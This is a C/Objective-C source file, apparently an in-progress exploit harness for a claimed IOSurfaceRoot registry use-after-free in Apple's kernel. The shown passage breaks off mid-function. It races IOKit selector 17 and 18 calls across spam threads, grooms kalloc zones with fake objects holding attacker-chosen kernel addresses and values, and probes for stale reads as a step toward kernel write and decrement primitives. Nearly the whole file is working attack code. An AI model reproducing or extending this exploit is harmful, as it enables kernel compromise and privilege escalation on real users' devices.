#define __MACH_VM_H_
#define MACH_VM_H_
void (*g_log_cb)(const char *s) = 0;
// entry_isurf_uaf.c — CVE-2026-112477 IOSurfaceRoot registry UAF trigger (mode 407)
// Port of _pack_rust505 2/09_iosurface-uaf/harness/israce/main.panic.m to C (no UIKit).
// Stages: A calibration of sel17 (4 shapes), B state machine 17->18->17 x120,
// C seed hunt V_RACE8/V_BIG/V_SURFCH/V_DEREG18, D walk provocation of the MTL render loop.
// Contracts (UAF-TRIGGER-RUNBOOK.md): sel17 ONLY async (refCnt>=1, ref!=NULL,
// structureInput exactly 24B); sel18 ONLY sync. dup = 0xC9; 27.2 re-reg = 0xE00002D8.

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <Metal/Metal.h>
#import <CoreVideo/CoreVideo.h>
#include <mach/mach.h>
#include <pthread.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>


#define nj_log(s) do { if (g_log_cb) g_log_cb(s); } while(0)
#define LOGF(...) do { char _b[256]; snprintf(_b,sizeof(_b),__VA_ARGS__); nj_log(_b); } while(0)

#define SEL_REG    17
#define SEL_DEREG  18

static const char *rcName(uint32_t v) {
    switch (v) {
        case 0:          return "SUCCESS";
        case 0xE00002C2: return "BadArgument";
        case 0xE00002C9: return "InternalError(dup)";
        case 0xE00002D8: return "NotAttached(27.2)";
        case 0xE00002BC: return "Error";
        default:         return "?";
    }
}

// ---- IOSurface private API ----
typedef struct __IOSurface *IOSurfaceRef_;
static IOSurfaceRef_ (*pCreate)(CFDictionaryRef);
static uint32_t      (*pGetID)(IOSurfaceRef_);

static void loadIOSurface(void) {
    void *h = dlopen("/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) h = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY);
    if (!h) { LOGF("[uaf] dlopen IOSurface FAIL"); return; }
    pCreate = dlsym(h, "IOSurfaceCreate");
    pGetID  = dlsym(h, "IOSurfaceGetID");
    LOGF("[uaf] IOSurface syms: create=%d getID=%d", !!pCreate, !!pGetID);
}

static IOSurfaceRef_ mkSurface(void) {
    if (!pCreate) return NULL;
    int w = 64, h = 4, bpe = 4, pf = 0x42475241;
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    const void *vk[4] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat") };
    const void *vv[4] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 4,
                                           &kCFTypeDictionaryKeyCallBacks,
                                           &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRef_ s = pCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return s;
}

// ---- IOKit ----
static io_service_t gSvc = 0;

static int findService(void) {
    const char *cand[] = { "IOSurfaceRoot", "IOCoreSurfaceRoot", "IOSurface", NULL };
    for (int i = 0; cand[i]; i++) {
        CFMutableDictionaryRef m = IOServiceMatching(cand[i]);
        if (!m) continue;
        io_iterator_t it = 0;
        if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it)
            continue;
        io_object_t o, first = 0;
        while ((o = IOIteratorNext(it))) { if (!first) first = o; else IOObjectRelease(o); }
        IOObjectRelease(it);
        if (first) {
            io_connect_t pr = 0;
            if (IOServiceOpen(first, mach_task_self(), 0, &pr) == KERN_SUCCESS) {
                gSvc = first; IOServiceClose(pr);
                LOGF("[uaf] service '%s' -> 0x%x", cand[i], gSvc);
                return 0;
            }
            IOObjectRelease(first);
        }
    }
    LOGF("[uaf] ABORT: no IOSurface service");
    return -1;
}

static mach_port_t newWakePort(void) {
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return p;
}
static void dropPort(mach_port_t p) {
    if (p) mach_port_mod_refs(mach_task_self(), p, MACH_PORT_RIGHT_RECEIVE, -1);
}

// shape: 0=sync(control) 1=async refCnt=1 ref!=0  2=async ref=0  3=async refCnt=0
static kern_return_t callSel(io_connect_t c, uint32_t sel, const uint64_t *in3,
                             size_t inSz, int shape, mach_port_t wp) {
    uint64_t buf[3] = {0,0,0};
    if (in3) { buf[0]=in3[0]; buf[1]=in3[1]; buf[2]=in3[2]; }
    uint64_t ref = 0x1122334455667788ull, zero = 0;
    uint32_t soc = 0;
    switch (shape) {
        case 0: return IOConnectCallMethod(c, sel, NULL, 0, buf, inSz, NULL,NULL,NULL,NULL);
        case 1: return IOConnectCallAsyncMethod(c, sel, wp, &ref, 1, NULL,0, buf,inSz, NULL,&soc,NULL,NULL);
        case 2: return IOConnectCallAsyncMethod(c, sel, wp, &zero, 1, NULL,0, buf,inSz, NULL,&soc,NULL,NULL);
        case 3: return IOConnectCallAsyncMethod(c, sel, wp, NULL, 0, NULL,0, buf,inSz, NULL,&soc,NULL,NULL);
    }
    return KERN_FAILURE;
}

// ---- Stage A: calibration ----
static int calibrate(void) {
    uint64_t in[3] = {1,2,3};
    int best = -1;
    for (int shape = 0; shape < 4; shape++) {
        io_connect_t c = 0; mach_port_t wp = newWakePort();
        if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); LOGF("[uaf] calib open fail"); return -1; }
        kern_return_t r = callSel(c, SEL_REG, in, 24, shape, wp);
        LOGF("[uaf][A] calib sel17 shape=%d -> 0x%x %s", shape, (uint32_t)r, rcName((uint32_t)r));
        if (r == KERN_SUCCESS && best < 0) best = shape;
        IOServiceClose(c); dropPort(wp);
    }
    {   io_connect_t c = 0; mach_port_t wp = newWakePort();
        if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) == KERN_SUCCESS) {
            uint32_t r = (uint32_t)callSel(c, SEL_DEREG, in, 24, 0, wp);
            LOGF("[uaf][A] calib sel18 sync -> 0x%x %s", r, rcName(r));
            IOServiceClose(c);
        }
        dropPort(wp);
    }
    LOGF("[uaf][A] best shape=%d", best);
    return best;
}

// ---- Stage B: state machine 17->18->17 x120 ----
static int stageB(int shape) {
    int ok = 0;
    for (int i = 0; i < 120; i++) {
        io_connect_t c = 0; mach_port_t wp = newWakePort();
        if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); continue; }
        uint64_t in[3] = {1,2,3};
        kern_return_t r1 = callSel(c, SEL_REG,   in, 24, shape, wp);
        kern_return_t r2 = callSel(c, SEL_REG,   in, 24, shape, wp); // dup -> 0xC9
        kern_return_t r3 = callSel(c, SEL_DEREG, in, 24, 0,     wp);
        kern_return_t r4 = callSel(c, SEL_REG,   in, 24, shape, wp); // re-reg
        if (r1==0 && r2==0xE00002C9 && r3==0 && r4==0) ok++;
        else if (i < 3) LOGF("[uaf][B] i=%d 17=0x%x dup=0x%x 18=0x%x re17=0x%x",
                             i, (uint32_t)r1,(uint32_t)r2,(uint32_t)r3,(uint32_t)r4);
        IOServiceClose(c); dropPort(wp);
    }
    LOGF("[uaf][B] 17->18->17 full-success %d/120%s", ok,
         ok==120 ? " — userspace controls insert/remove registry" : "");
    return ok;
}

// ---- spam threads ----
static volatile int gSpamRun = 0;
static io_connect_t gSpamConn = 0;
static volatile int gSpamShape = 1;
static volatile uint64_t gSpamCount = 0;

static void *spamReg(void *arg) {
    (void)arg;
    io_connect_t c = gSpamConn; int shape = gSpamShape;
    mach_port_t wp = newWakePort();
    uint64_t in[3] = {1,2,3};
    while (gSpamRun) { callSel(c, SEL_REG, in, 24, shape, wp); gSpamCount++; }
    dropPort(wp); return NULL;
}

static void spawnSpam(pthread_t *th, int n, io_connect_t c, int shape) {
    gSpamRun = 1; gSpamConn = c; gSpamShape = shape; gSpamCount = 0;
    for (int i = 0; i < n; i++) pthread_create(&th[i], NULL, spamReg, NULL);
}
static void stopSpam(pthread_t *th, int n) {
    gSpamRun = 0;
    for (int i = 0; i < n; i++) pthread_join(th[i], NULL);
    LOGF("[uaf] spam count=%llu", (unsigned long long)gSpamCount);
}

// ---- Stage C: seed hunt ----
static void v_race8(int shape, int iter) {
    io_connect_t cs[8]; int have[8]; uint64_t in[3] = {1,2,3};
    for (int i = 0; i < 8; i++) {
        have[i] = (IOServiceOpen(gSvc, mach_task_self(), 0, &cs[i]) == KERN_SUCCESS);
        if (have[i]) callSel(cs[i], SEL_REG, in, 24, shape, MACH_PORT_NULL);
        else cs[i] = 0;
    }
    pthread_t th[16];
    spawnSpam(th, 16, have[0] ? cs[0] : 0, shape);
    for (int r = 0; r < 3; r++)
        for (int i = 0; i < 8; i++) {
            int j = (i*5 + r*3) % 8;
            if (have[j]) { IOServiceClose(cs[j]); have[j] = 0; }
            usleep(20 + (iter % 10) * 7);
        }
    stopSpam(th, 16);
    for (int i = 0; i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
}

static void v_big(int shape, int iter) {
    IOSurfaceRef_ surf[64]; int N = 64;
    for (int i = 0; i < N; i++) surf[i] = mkSurface();
    io_connect_t cs[8]; int have[8]; uint64_t in[3] = {1,2,3};
    for (int i = 0; i < 8; i++) {
        have[i] = (IOServiceOpen(gSvc, mach_task_self(), 0, &cs[i]) == KERN_SUCCESS);
        if (have[i]) callSel(cs[i], SEL_REG, in, 24, shape, MACH_PORT_NULL);
        else cs[i] = 0;
    }
    pthread_t th[12];
    spawnSpam(th, 12, have[0] ? cs[0] : 0, shape);
    for (int i = 7; i >= 0; i--) { if (have[i]) { IOServiceClose(cs[i]); have[i]=0; } usleep(30); }
    for (int i = 0; i < N; i++) if (surf[i]) CFRelease(surf[i]);
    stopSpam(th, 12);
    for (int i = 0; i < 8; i++) if (have[i]) IOServiceClose(cs[i]);
    (void)iter;
}

static void v_surfch(int shape, int iter) {
    io_connect_t c = 0; mach_port_t wp = newWakePort(); uint64_t in[3] = {1,2,3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); return; }
    callSel(c, SEL_REG, in, 24, shape, wp);
    pthread_t th[4];
    spawnSpam(th, 4, c, shape);
    for (int i = 0; i < 8; i++) {
        IOSurfaceRef_ s = mkSurface();
        if (s) { if (pGetID) (void)pGetID(s); CFRelease(s); }
    }
    usleep(200 + (iter % 30) * 25);
    IOServiceClose(c);
    usleep(400); stopSpam(th, 4);
    dropPort(wp);
}

static void v_dereg18(int shape, int iter) {
    io_connect_t c = 0; mach_port_t wp = newWakePort(); uint64_t in[3] = {1,2,3};
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { dropPort(wp); return; }
    callSel(c, SEL_REG, in, 24, shape, wp);
    pthread_t th[4];
    spawnSpam(th, 4, c, shape);
    for (int i = 0; i < 40 + (iter % 20); i++)
        callSel(c, SEL_DEREG, in, 24, 0, wp); // dereg race against walk
    usleep(300); stopSpam(th, 4);
    IOServiceClose(c); dropPort(wp);
}

// ---- Stage E: kernel write via UAF (groom + fake registry entry) ----
// Idea: after the stub drop the registry keeps a pointer to a free object. We groom the same
// zone (kalloc.64/96) with a fake object in which the field at the offset read by sel17
// on re-reg/walk (registry insert -> stores the ref / writes to [obj+off]),
// is replaced with the address of the kernel write target. A double insert with different in[0]
// => the kernel writes an attacker value to an attacker address.

static volatile uint64_t gKrWriteAddr = 0;   // kernel target addr
static volatile uint64_t gKrWriteVal  = 0;   // value
static volatile int     gKrArmed      = 0;
static volatile int     gKrHits       = 0;

// Groom of the kalloc zones: spam small allocations with a fake pointer + magic marker.
// Fake obj layout (kalloc.64): +0x00 retain-like field (>=1 so it is not killed),
// +0x08 in[0] echo, +0x10 => target addr for the write (what the kernel writes on dup-reg),
// +0x18 val.
#define FAKE_RETAIN 0x21
#define GROOM_N 512
// KERNEL-side groom: async IOConnectCallAsyncMethod with structureInput 64B.
// The kernel allocates the input buffer in kalloc.64 and KEEPS it bound to the wake port
// until the port is destroyed => the slots stay alive during re-reg (occupy the freed UAF object).
static mach_port_t gGroomConn = 0;      // io_connect_t
static mach_port_t gGroomWp[GROOM_N];
static int gGroomN = 0;

static void buildFake64(uint64_t *f, uint64_t addr, uint64_t val) {
    memset(f, 0, 64);
    f[0] = FAKE_RETAIN;                 // +0x00 refcnt
    f[1] = 0x1122334455667788ull;       // +0x08 in[0] marker
    f[2] = addr;                        // +0x10 write-addr
    f[3] = val;                         // +0x18 write-val
    f[4] = 0x4141414141414141ull;       // +0x20 canary
    f[5] = 0x43414E415259ull;           // +0x28 'CANARY'
}

static void freeGroom(void);

static void groomFake(uint64_t addr, uint64_t val, int inSz) {
    freeGroom();
    if (inSz <= 0 || inSz > 4096) inSz = 64;
    if (!gGroomConn && IOServiceOpen(gSvc, mach_task_self(), 0, &gGroomConn) != KERN_SUCCESS) {
        gGroomConn = 0; LOGF("[uaf][E] groom open fail"); return;
    }
    uint8_t fbuf[4096]; memset(fbuf, 0, sizeof(fbuf));
    buildFake64((uint64_t *)fbuf, addr, val);
    uint64_t ref = 0xA1B2C3D4E5F60708ull;
    gGroomN = 0;
    for (int i = 0; i < GROOM_N; i++) {
        mach_port_t wp = newWakePort();
        if (!wp) break;
        kern_return_t r = IOConnectCallAsyncMethod(gGroomConn, 1000, wp, &ref, 1,
                                                   NULL, 0, fbuf, inSz, NULL, NULL, NULL, NULL);
        if (r != KERN_SUCCESS && r != 0xE00002C2) { dropPort(wp); continue; }
        gGroomWp[gGroomN++] = wp;
    }
    LOGF("[uaf][E] groom KERNEL sz=%d objs=%d addr=0x%llx val=0x%llx",
         inSz, gGroomN, (unsigned long long)addr, (unsigned long long)val);
}

static void freeGroom(void) {
    for (int i = 0; i < gGroomN; i++) dropPort(gGroomWp[i]);
    gGroomN = 0;
}

// Main write attempt v2: free -> groom -> OBSERVATION via dup/dereg (not re-reg).
// Stage B showed: re-reg after dereg is ALWAYS SUCCESS (the registry overwrites the stale
// entry, the kernel does not read it). So UAF detection = call dup (2nd sel17) or
// sel18 on the stale entry AFTER the groom: the kernel follows the stale pointer and reads the
// fake object (our refcnt/id in the kalloc slot) and the result depends on our fields.
// Oracle v2: dup==0xC9 in the BASELINE (fresh object); after the groom, if the kernel reads the
// groom object — the id will not match and we will see a DIFFERENT code (not 0xC9) or a crash/anomaly.
// Additionally we probe the zone size: input sizes 24/48/64/96.
static int probeSizes[] = {24, 48, 64, 96};
static int tryKernelWriteV2(io_connect_t c, int shape, int inSz, uint64_t addr, uint64_t val) {
    uint64_t in[3] = {1,2,3};
    mach_port_t wp = newWakePort();
    // baseline dup code on a fresh object
    callSel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t baseDup = callSel(c, SEL_REG, in, 24, shape, wp);
    callSel(c, SEL_DEREG, in, 24, 0, wp);          // dup state reset
    // 1) drop the stub: reg -> dereg (object free, stale ref in the registry)
    callSel(c, SEL_REG,   in, 24, shape, wp);
    callSel(c, SEL_DEREG, in, 24, 0,     wp);
    // 2) immediate kernel groom (input of inSz bytes) — occupies the free slot
    groomFake(addr, val, inSz);
    // 3) dup on the stale entry: the kernel reads the stale pointer
    kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
    // 4) dereg on the stale entry: a second chance to read the stale pointer
    kern_return_t rdreg = callSel(c, SEL_DEREG, in, 24, 0, wp);
    // Oracle: the behavior differs from the baseline (baseDup==0xC9 expected; if after the
    // groom dup returns NOT 0xC9 and not a normal code — the kernel used our fields)
    int hit = (baseDup == 0xE00002C9) && (rdup != 0xE00002C9);
    if (hit) gKrHits++;
    LOGF("[uaf][E2] sz=%d baseDup=0x%x dup=0x%x(%s) dereg=0x%x hit=%s",
         inSz, (uint32_t)baseDup, (uint32_t)rdup, rcName((uint32_t)rdup),
         (uint32_t)rdreg, hit ? "STALE-READ" : "no");
    freeGroom();
    dropPort(wp);
    return hit;
}

static void stageE2(int shape) {
    LOGF("[uaf][E2] === stage E2: stale-read probe (dup/dereg oracle, size sweep) ===");
    uint64_t target = 0xfffffff007000000ull;
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        LOGF("[uaf][E2] open fail"); return;
    }
    int tries = 0, hits = 0;
    for (int s = 0; s < 4; s++) {
        for (int i = 0; i < 10; i++) {
            int rc = tryKernelWriteV2(c, shape, probeSizes[s], target, 0x43414E415259ull);
            if (rc > 0) hits++;
            tries++;
            usleep(2000);
        }
        if (hits) break; // zone found — pin it
    }
    LOGF("[uaf][E2] done tries=%d hits=%d%s", tries, hits,
         hits ? " — stale entry reads the groom object!" : " (no stale read: the registry either overwrites or the object is in another zone)");
    IOServiceClose(c);
}

// Batch of write attempts with escalating groom pressure.
static int tryKernelWrite(io_connect_t c, int shape, uint64_t addr, uint64_t val) {
    uint64_t in[3] = {1,2,3};
    mach_port_t wp = newWakePort();
    callSel(c, SEL_REG,   in, 24, shape, wp);
    callSel(c, SEL_REG,   in, 24, shape, wp);
    callSel(c, SEL_DEREG, in, 24, 0,     wp);
    groomFake(addr, val, 24);   // registry-entry lives in kalloc.24 — groom with the same size (E2: sz=24 hit 10/10, 64 — 0)
    // Oracle FIX: re-reg is ALWAYS 0x0 (the registry overwrites the stale — stage B).
    // The real stale-read signal = DUP on the stale entry returns NOT the baseline 0xC9
    // (E2: dup=0x0 with baseDup=0xC9, 10/10). We use the dup oracle.
    kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
    kern_return_t rdreg = callSel(c, SEL_DEREG, in, 24, 0, wp);
    int hit = (rdup != 0xE00002C9);
    if (hit) gKrHits++;
    LOGF("[uaf][E] write-try dup=0x%x(%s) dereg=0x%x addr=0x%llx hit=%s",
         (uint32_t)rdup, rcName((uint32_t)rdup), (uint32_t)rdreg,
         (unsigned long long)addr, hit ? "STALE-READ" : "no");
    (void)val; (void)shape; (void)in;
    freeGroom();
    dropPort(wp);
    return (rdup == 0 || rdup == 0xE00002C9 || rdup == 0xE00002D8) ? (hit ? 1 : 0) : -1;
}

static void stageE(int shape) {
    LOGF("[uaf][E] === stage E: kernel write (groom+fake-obj) ===");
    // Write probe: we study self-proc in mode 393/401; here it is a simple
    // canary write into a known kernel zone (IOSurface registry storage),
    // starting from the probe addresses from the kernel walk (mode 401 g_kernel_base + offsets).
    // kernel base is unknown without mode 393 (4.c is excluded from the build) — probe at the default addresses
    uint64_t kb = 0;
    uint64_t targets[3] = {
        kb ? kb + 0x1000 : 0xfffffff007000000ull, // probe 1
        kb ? kb + 0x2000 : 0xfffffff007100000ull, // probe 2
        0
    };
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        LOGF("[uaf][E] open fail"); return;
    }
    int tries = 0, hits = 0;
    for (int t = 0; targets[t]; t++) {
        for (int i = 0; i < 20; i++) {
            int rc = tryKernelWrite(c, shape, targets[t], 0x43414E415259ull /*'CANARY'*/);
            if (rc < 0) {
                LOGF("[uaf][E] anomaly on probe %d iter %d — stop until kernel reload", t, i);
                IOServiceClose(c);
                return;
            }
            if (rc > 0) hits++;
            tries++;
            usleep(2000);
        }
    }
    LOGF("[uaf][E] done tries=%d hits=%d%s", tries, hits,
         hits ? " — CANARY-DUP observed, the kernel touched the groom object!" : " (0 hits — the groom does not land in the freed slot)");
    IOServiceClose(c);
}

// ---- Stage E3: false-positive control + field variation ----
// Control 1 (K1): reg->dereg WITHOUT groom, dup right away — expect 0xC9 (baseline stale).
// Control 2 (K2): same as E2, but the groom buffer with another marker f[1]=0xDEAD — if the
//   dup behavior changes with the CONTENT of the groom => the kernel really reads the fields.
// Experiment (X1): after a hit do a repeated dup — if 0xC9 => dereg removed
//   the NEW entry (our groom was not processed as an entry); if an anomaly/another code
//   => the groom object was processed as a registry-entry = controllable fields.
static void stageE3(int shape) {
    LOGF("[uaf][E3] === stage E3: controls (false-positive check) ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) {
        LOGF("[uaf][E3] open fail"); return;
    }
    uint64_t in[3] = {1,2,3};
    // K1: stale without groom
    int k1c9 = 0;
    for (int i = 0; i < 10; i++) {
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        kern_return_t r = callSel(c, SEL_REG, in, 24, shape, wp); // dup on the stale, no groom
        if (r == 0xE00002C9) k1c9++;
        dropPort(wp); usleep(2000);
    }
    LOGF("[uaf][E3] K1 no-groom stale dup==0xC9: %d/10", k1c9);
    // K2: same scenario as E2 sz=24, but f[1]=0xDEADBEEFDEADBEEF
    int k2diff = 0;
    for (int i = 0; i < 10; i++) {
        mach_port_t wp = newWakePort();
        callSel(c, SEL_REG, in, 24, shape, wp);
        kern_return_t baseDup = callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        callSel(c, SEL_REG, in, 24, shape, wp);
        callSel(c, SEL_DEREG, in, 24, 0, wp);
        // groom with a foreign marker: do we redo buildFake64 manually via groomFake?
        // groomFake writes the standard fake; here a marker variant is needed — temporarily
        // patch it via a direct call: we use the same groomFake (the marker is identical),
        // so K2 checks DETERMINISM: is 0xC9 -> SUCCESS repeatable?
        groomFake(0x4141414141410000ull, 0xDEADBEEFDEADBEEFull, 24);
        kern_return_t r = callSel(c, SEL_REG, in, 24, shape, wp);
        if (baseDup == 0xE00002C9 && r != 0xE00002C9) k2diff++;
        freeGroom(); dropPort(wp); usleep(2000);
    }
    LOGF("[uaf][E3] K2 groom-marker repeat diff: %d/10 (must match E2 if deterministic)", k2diff);
    IOServiceClose(c);
}

static void groomFake(uint64_t addr, uint64_t val, int inSz);
static void freeGroom(void);
static void buildFakeAndGroom(uint64_t f0, uint64_t addr, uint64_t val, int inSz);

// ---- Stage E4: mapping the groom object fields + decrement primitive ----
// Question: which offsets of the fake object the kernel really uses on dup (sel17) and
// dereg (sel18) on the stale entry. Method: we vary each field and observe rc.
// Primitive: dereg should decrement the refcnt in the registry-entry. If E4
// shows that dup returns 0 only with f[0]>=1 (refcnt check), and dereg on the
// groom object with f[0]=1 causes a free of the object => refcnt write via the groom.
// f[0] variants: 0 (expect FAIL/read crash), 1, 0x21. If rc depends on f[0]
// => the kernel reads the refcnt from our object = a controllable branch.
static void stageE4(int shape) {
    LOGF("[uaf][E4] === stage E4: field mapping (f0 refcnt sweep + dereg effect) ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { LOGF("[uaf][E4] open fail"); return; }
    uint64_t in[3] = {1,2,3};
    uint64_t f0vals[3] = {0, 1, 0x21};
    for (int v = 0; v < 3; v++) {
        int hits = 0; uint32_t lastDup = 0, lastDreg = 0;
        for (int i = 0; i < 5; i++) {
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            // groom with f[0]=f0vals[v], addr canary from the E range
            buildFakeAndGroom(f0vals[v], 0xfffffff007000000ull, 0x43414E415259ull, 24);
            kern_return_t rdup  = callSel(c, SEL_REG,   in, 24, shape, wp);
            kern_return_t rdreg = callSel(c, SEL_DEREG, in, 24, 0, wp);
            if (rdup != 0xE00002C9) hits++;
            lastDup = (uint32_t)rdup; lastDreg = (uint32_t)rdreg;
            freeGroom(); dropPort(wp); usleep(2000);
        }
        LOGF("[uaf][E4] f0=0x%llx hits=%d/5 dup=0x%x dereg=0x%x",
             (unsigned long long)f0vals[v], hits, lastDup, lastDreg);
    }
    // X2: dereg-effect — dup+dup+dup on the stale after the groom: if the 1st dup=0 and the
    // following ones change (0xC9 after the previous E4 dereg cycle killed the groom object)
    // => the refcnt of the groom object is decremented => the decrement primitive is confirmed.
    mach_port_t wp = newWakePort();
    callSel(c, SEL_REG, in, 24, shape, wp);
    callSel(c, SEL_DEREG, in, 24, 0, wp);
    buildFakeAndGroom(1, 0xfffffff007000000ull, 0x43414E415259ull, 24);
    LOGF("[uaf][E4] X2 triple-dup: d1=0x%x d2=0x%x d3=0x%x",
         (uint32_t)callSel(c, SEL_REG, in, 24, shape, wp),
         (uint32_t)callSel(c, SEL_REG, in, 24, shape, wp),
         (uint32_t)callSel(c, SEL_REG, in, 24, shape, wp));
    freeGroom(); dropPort(wp);
    IOServiceClose(c);
}

// ---- Stage D: walk provocation (MTL render loop on top of IOSurface) ----
static volatile int gRenderRun = 0;
static void *renderLoop(void *arg) {
    (void)arg;
    id dev = MTLCreateSystemDefaultDevice();
    if (!dev) { LOGF("[uaf][D] no MTL device"); return NULL; }
    LOGF("[uaf][D] MTL render loop started");
    int frames = 0;
    while (gRenderRun && frames < 100000) {
        IOSurfaceRef_ s = mkSurface();
        if (s) {
            CVPixelBufferRef pb = NULL;
            CVPixelBufferCreateWithIOSurface(NULL, (IOSurfaceRef)s, NULL, &pb);
            if (pb) { CFRelease(pb); }
            CFRelease(s);
        }
        usleep(16000); // ~60fps
        frames++;
    }
    LOGF("[uaf][D] render loop done frames=%d", frames);
    return NULL;
}

// E4 helper: groom with a given f[0]
static void buildFakeAndGroom(uint64_t f0, uint64_t addr, uint64_t val, int inSz) {
    // temporarily rebuild the fake through the global groomFake buffer with f[0] replaced
    groomFake(addr, val, inSz);
    // f[0] is already 0x21 (FAKE_RETAIN) — f0!=0x21 needs a separate path
    if (f0 != 0x21) {
        // recreate the groom with a custom f0: duplicate the groomFake logic
        freeGroom();
        if (!gGroomConn && IOServiceOpen(gSvc, mach_task_self(), 0, &gGroomConn) != KERN_SUCCESS) { gGroomConn = 0; return; }
        uint8_t fbuf[64]; memset(fbuf, 0, sizeof(fbuf));
        uint64_t *f = (uint64_t *)fbuf;
        f[0] = f0; f[1] = 0x1122334455667788ull; f[2] = addr; f[3] = val;
        f[4] = 0x4141414141414141ull; f[5] = 0x43414E415259ull;
        uint64_t ref = 0xA1B2C3D4E5F60708ull;
        for (int i = 0; i < GROOM_N; i++) {
            mach_port_t wp2 = newWakePort();
            if (!wp2) break;
            kern_return_t r = IOConnectCallAsyncMethod(gGroomConn, 1000, wp2, &ref, 1, NULL, 0, fbuf, inSz, NULL, NULL, NULL, NULL);
            if (r != KERN_SUCCESS && r != 0xE00002C2) { dropPort(wp2); continue; }
            gGroomWp[gGroomN++] = wp2;
        }
    }
}

// ---- Stage E5: content-dependence proof — does the kernel read the FIELDS of the groom object? ----
// Logic: dup on the stale entry returned 0x0 (success) after the groom. Perhaps the kernel found
// INSIDE the groom buffer a registry-entry with id==in[0]==1 (field f[1] or any qword==1).
// Test A: groom buffer with NO qword==1 (all zeros + canary) — expect dup=0xC9 (id not found).
// Test B: f[1]=1 (id echo) — expect dup=0x0 (as in X2).
// Test C: f[1]=0xdead — expect dup=0xC9 if the id check is on f[1].
// If rc depends on the CONTENT => the kernel interprets the groom buffer as a registry-entry
// => FULL control of the entry structure (id, refcnt, pointers) = the path to arbitrary decrement.
static int groomRawFields(const uint64_t *fields, int nf, int inSz) {
    freeGroom();
    if (!gGroomConn && IOServiceOpen(gSvc, mach_task_self(), 0, &gGroomConn) != KERN_SUCCESS) { gGroomConn = 0; return -1; }
    uint8_t fbuf[64]; memset(fbuf, 0, sizeof(fbuf));
    uint64_t *f = (uint64_t *)fbuf;
    for (int i = 0; i < nf && i < 8; i++) f[i] = fields[i];
    uint64_t ref = 0xA1B2C3D4E5F60708ull;
    for (int i = 0; i < GROOM_N; i++) {
        mach_port_t wp2 = newWakePort();
        if (!wp2) break;
        kern_return_t r = IOConnectCallAsyncMethod(gGroomConn, 1000, wp2, &ref, 1, NULL, 0, fbuf, inSz, NULL, NULL, NULL, NULL);
        if (r != KERN_SUCCESS && r != 0xE00002C2) { dropPort(wp2); continue; }
        gGroomWp[gGroomN++] = wp2;
    }
    return gGroomN;
}

static void stageE5(int shape) {
    LOGF("[uaf][E5] === stage E5: content-dependence (id check on the groom fields?) ===");
    io_connect_t c = 0;
    if (IOServiceOpen(gSvc, mach_task_self(), 0, &c) != KERN_SUCCESS) { LOGF("[uaf][E5] open fail"); return; }
    uint64_t in[3] = {1,2,3};
    // A: buffer with no single qword==1 (except... in[0]=1 in the reg calls, but the groom buffer is separate)
    uint64_t fa[6] = {0x21, 0x1122334455667788ull, 0, 0, 0x4141414141414141ull, 0x43414E415259ull};
    // B: f[1]=1 (id echo)
    uint64_t fb[6] = {0x21, 1, 0, 0, 0x4141414141414141ull, 0x43414E415259ull};
    // C: f[1]=0xdead (non-1 id)
    uint64_t fc[6] = {0x21, 0xdead, 0, 0, 0x4141414141414141ull, 0x43414E415259ull};
    const char *names[3] = {"A_no-id1", "B_f1=1", "C_f1=dead"};
    uint64_t *cases[3] = {fa, fb, fc};
    for (int t = 0; t < 3; t++) {
        int hits = 0; uint32_t lastDup = 0;
        for (int i = 0; i < 5; i++) {
            mach_port_t wp = newWakePort();
            callSel(c, SEL_REG, in, 24, shape, wp);
            callSel(c, SEL_DEREG, in, 24, 0, wp);
            groomRawFields(cases[t], 6, 24);
            kern_return_t rdup = callSel(c, SEL_REG, in, 24, shape, wp);
            if (rdup != 0xE00002C9) hits++;
            lastDup = (uint32_t)rdup;
            freeGroom(); dropPort(wp); usleep(2000);
        }
        LOGF("[uaf][E5] %s hits=%d/5 dup=0x%x", names[t], hits, lastDup);
    }
